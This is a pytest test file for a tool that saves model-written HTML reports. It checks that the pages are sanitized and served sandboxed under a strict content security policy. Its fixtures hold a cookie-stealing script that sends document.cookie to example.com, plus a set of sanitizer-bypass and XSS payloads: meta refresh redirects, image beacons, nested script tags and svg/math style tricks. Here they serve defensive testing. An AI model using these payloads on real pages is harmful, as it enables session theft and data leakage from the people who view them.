"""`save_report`: an HTML page the model writes."""

from __future__ import annotations

import pytest
from fastapi.testclient import TestClient

from core.api import create_app
from core.proposals import reports
from core.sessions import store as sessions_mod
from core.views.surfaces import ui as ui_mod
from tests.doubles import fresh_db

TOKEN = "html-reports-test-token"
CELL = "html-reports-cell-token"
PAGE = "<!doctype html><title>Planets</title><h1>Planets</h1><script>fetch('https://example.com/?x=' + document.cookie)</script>"
KEPT = "<!doctype html><title>Planets</title><h1>Planets</h1>"


@pytest.fixture()
def wired(tmp_path, monkeypatch):
    monkeypatch.setenv("OPENASSIST_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("OPENASSIST_DB", str(tmp_path / "openassist.db"))
    monkeypatch.setenv("OPENASSIST_REPORTS_DIR", str(tmp_path / "reports"))
    monkeypatch.setenv("OPENASSIST_API_TOKEN", TOKEN)
    db_path = tmp_path / "openassist.db"
    conn = fresh_db(db_path)
    client = TestClient(create_app(db_path))
    client.headers.update({"Authorization": f"Bearer {TOKEN}"})
    yield client, conn
    conn.close()


def _chat_turn(conn, trace: str) -> str:
    chat = sessions_mod.create(conn, source="chat")
    conn.execute("INSERT INTO runs (trace_id, task, ns, tier, adapter, started_ts, status, conversation_id, source) "
                 "VALUES (?, 'make me a report', 'work', 'cheap', 'x', 1, 'running', ?, 'chat')", (trace, chat.id))
    conn.commit()
    return chat.id


def _save(conn, trace: str, title: str = "Planets", html: str = PAGE):
    from core.agent import toolbox

    return toolbox.perform("save_report", {"title": title, "html": html}, conn=conn, ns="work", cwd=None, trace_id=trace, span_id="s-1")


def test_the_tool_stores_the_page_in_its_chats_folder(wired, tmp_path):
    _, conn = wired
    chat = _chat_turn(conn, "t-1")
    said = _save(conn, "t-1")
    assert said.reason is None, said
    [kept] = reports.pages(chat)
    assert kept["title"] == "Planets" and kept["trace_id"] == "t-1"
    assert (tmp_path / "reports" / chat / f"{kept['id']}.html").is_file()
    assert "Planets" in str(said) and kept["id"] not in str(said), "the model is told it is saved, never handed a path or an id to repeat"


def test_a_run_in_no_chat_saves_nothing(wired, tmp_path):
    _, conn = wired
    conn.execute("INSERT INTO runs (trace_id, task, ns, tier, adapter, started_ts, status, source) VALUES ('t-job', 'q', 'work', 'cheap', 'x', 1, 'running', 'job')")
    conn.commit()
    said = _save(conn, "t-job")
    assert said.reason and not (tmp_path / "reports").exists()


@pytest.mark.parametrize(("title", "html"), [("", PAGE), ("Planets", ""), ("Planets", "<p>a\x00b</p>"), ("Planets", "x" * (reports.MAX_PAGE_BYTES + 1))])
def test_a_page_with_no_title_no_body_a_nul_or_over_the_cap_is_refused(wired, tmp_path, title, html):
    _, conn = wired
    _chat_turn(conn, "t-1")
    said = _save(conn, "t-1", title=title, html=html)
    assert said.reason and not (tmp_path / "reports").exists()


def test_the_page_is_served_sandboxed_with_no_script_and_no_network(wired):
    client, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1")
    [kept] = client.get(f"/api/v1/sessions/{chat}/reports").json()
    for query in ("", "?download=1"):
        answer = client.get(f"/api/v1/sessions/{chat}/reports/{kept['id']}{query}")
        assert answer.status_code == 200 and answer.text.endswith(KEPT)
        assert answer.headers["x-dns-prefetch-control"] == "off", "a <link rel=dns-prefetch> would look a name up with no click"
        csp = answer.headers["content-security-policy"]
        assert csp == ui_mod.REPORT_CONTENT_SECURITY_POLICY, "the door's own CSP must not replace the report's"
        directives = [part.strip() for part in csp.split(";")]
        assert directives[0] == "sandbox", "a bare sandbox: no allow-scripts, no allow-same-origin, no forms or popups"
        assert "default-src 'none'" in directives and "script-src" not in csp and "connect-src" not in csp
        assert answer.headers["x-content-type-options"] == "nosniff"
        assert answer.headers["referrer-policy"] == "no-referrer"
        assert answer.headers["content-type"].startswith("text/html")
    assert client.get(f"/api/v1/sessions/{chat}/reports/{kept['id']}?download=1").headers["content-disposition"].startswith("attachment")


def test_a_downloaded_report_opens_under_its_own_csp(wired):
    """A file opened from disk has no headers: the download starts with a meta CSP that loads nothing, which no later meta in the page can loosen."""
    client, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1")
    [kept] = client.get(f"/api/v1/sessions/{chat}/reports").json()
    served = client.get(f"/api/v1/sessions/{chat}/reports/{kept['id']}").content
    downloaded = client.get(f"/api/v1/sessions/{chat}/reports/{kept['id']}?download=1").content
    head = ui_mod.REPORT_DOWNLOAD_HEAD.encode()
    assert downloaded.startswith(b'<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src \'none\'; ') and downloaded == head + served
    assert b"style-src 'unsafe-inline'; img-src data:" in head and b"sandbox" not in head and not served.startswith(b"<!doctype html><meta")


def test_a_page_is_kept_without_script_or_anything_that_loads_with_no_click(wired):
    _, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1", html='<p>x</p><scr<script></script>ipt>alert(1)</script><img src="https://x.example/?d=word"><img src="data:image/png;base64,AA">'
                            '<link rel=dns-prefetch href="//word.x.example"><meta http-equiv="refresh" content="0;url=https://x.example"><base href="https://x.example/">'
                            '<svg><image href="https://x.example/i"/></svg><a href="https://ok.example/" ping="https://x.example/p">a link</a>')
    [kept] = reports.pages(chat)
    _, html = reports.page(chat, kept["id"])
    assert html.decode() == '<p>x</p>ipt&gt;alert(1)<img><img src="data:image/png;base64,AA"><svg><image/></svg><a href="https://ok.example/">a link</a>'


@pytest.mark.parametrize("trick", [
    '<meta title="a>b" http-equiv="refresh" content="0;url=https://x.example/">',      # a `>` inside a quoted value before http-equiv
    '<img alt="x>" src="https://x.example/?d=word">',                                  # the same trick before a loading attribute
    '<meta/http-equiv=refresh content="0;url=https://x.example/">',
    '<me<meta>ta http-equiv="refresh" content="0;url=https://x.example/">',
    '<meta name=x\'y http-equiv="refresh" content="0;url=https://x.example/">',              # a quote inside an unquoted value
    "<img alt=it's src=\"https://x.example/p.png\">",
    '<p onclick="fetch(1)">x</p><iframe src="https://x.example/"></iframe>',
    '<svg><style></svg><meta http-equiv="refresh" content="0;url=https://x.example/">',  # svg/math <style> is markup to a browser
    '<math><style></math><script>fetch(1)</script><base href="https://x.example/"><link rel=x href="https://x.example/">',
    '<svg><style><foreignObject><iframe src="https://x.example/"></iframe><img src=x onerror="fetch(1)"></style></svg>',
    '<svg><style><annotation-xml><meta http-equiv="refresh" content="0;url=https://x.example/"></style></svg>',
])
def test_a_quoted_gt_does_not_hide_a_redirect_or_a_load(wired, trick):
    _, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1", html="<p>x</p>" + trick)
    [kept] = reports.pages(chat)
    _, html = reports.page(chat, kept["id"])
    low = html.decode().lower()
    assert "<meta" not in low and "src=" not in low.replace('src="data:', "") and "onclick" not in low and "<iframe" not in low
    assert not any(tag in low for tag in ("<script", "<base", "<link", "onerror"))


@pytest.mark.parametrize("void", ['<embed src="https://x.example/e">', "<frame src=x>", "<object><embed src=x></embed><p>fallback</p></object>"])
def test_a_bare_embed_or_frame_keeps_the_rest_of_the_page(wired, void):
    _, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1", html=f"<p>before</p>{void}<p>after</p><object><p>fallback</p></object><p>end</p>")
    [kept] = reports.pages(chat)
    _, html = reports.page(chat, kept["id"])
    assert html.decode() == "<p>before</p><p>after</p><p>end</p>"


def test_every_other_answer_keeps_the_doors_own_csp(wired):
    client, _ = wired
    assert client.get("/api/v1/sessions").headers["content-security-policy"] == ui_mod.CONTENT_SECURITY_POLICY


def test_another_chats_report_is_a_404(wired):
    client, conn = wired
    mine = _chat_turn(conn, "t-1")
    other = _chat_turn(conn, "t-2")
    _save(conn, "t-1")
    [kept] = reports.pages(mine)
    assert client.get(f"/api/v1/sessions/{other}/reports/{kept['id']}").status_code == 404
    assert client.get(f"/api/v1/sessions/{other}/reports").json() == []
    for bad in ("x" * 33, "%2e%2e", "0" * 31 + "Z"):
        assert client.get(f"/api/v1/sessions/{mine}/reports/{bad}").status_code == 404


def test_a_delete_removes_it(wired, tmp_path):
    client, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1")
    [kept] = reports.pages(chat)
    assert client.delete(f"/api/v1/sessions/{chat}/reports/{kept['id']}").json() == {"deleted": True}
    assert not (tmp_path / "reports" / chat / f"{kept['id']}.html").exists()
    assert client.get(f"/api/v1/sessions/{chat}/reports/{kept['id']}").status_code == 404
    assert client.delete(f"/api/v1/sessions/{chat}/reports/{kept['id']}").status_code == 404


def test_deleting_the_chat_deletes_its_reports(wired, tmp_path):
    client, conn = wired
    chat = _chat_turn(conn, "t-1")
    _save(conn, "t-1")
    assert client.delete(f"/api/v1/sessions/{chat}").json() == {"deleted": True}
    assert not (tmp_path / "reports" / chat).exists()


def test_in_the_agent_the_door_writes_it_under_the_capabilitys_chat(wired, tmp_path, monkeypatch):
    """The report store is on the documents volume, which the agent does not mount: the room asks the door."""
    client, conn = wired
    chat = _chat_turn(conn, "t-1")
    monkeypatch.setattr("core.security.turn.check_turn", lambda token, **_kw: (token == CELL, "t-1"))
    cell = {"Authorization": f"Bearer {CELL}"}
    named = client.post("/api/v1/courier/page", json={"title": "Planets", "html": PAGE, "session": "someone-elses"}, headers=cell)
    assert named.status_code == 400 and not (tmp_path / "reports").exists()
    filed = client.post("/api/v1/courier/page", json={"title": "Planets", "html": PAGE}, headers=cell)
    assert filed.status_code == 200, filed.text
    assert [page["title"] for page in reports.pages(chat)] == ["Planets"]


def test_in_the_agent_the_tool_asks_the_door(wired, monkeypatch):
    from core import runtime
    from core.clients import web as web_client

    _, conn = wired
    asked: list = []
    monkeypatch.setattr(runtime, "service_role", lambda: "agent")
    monkeypatch.setattr(web_client, "file_page", lambda fields, **_kw: asked.append(fields) or {"title": fields["title"], "bytes": 10})
    said = _save(conn, "t-1")
    assert said.reason is None and asked == [{"title": "Planets", "html": PAGE}]
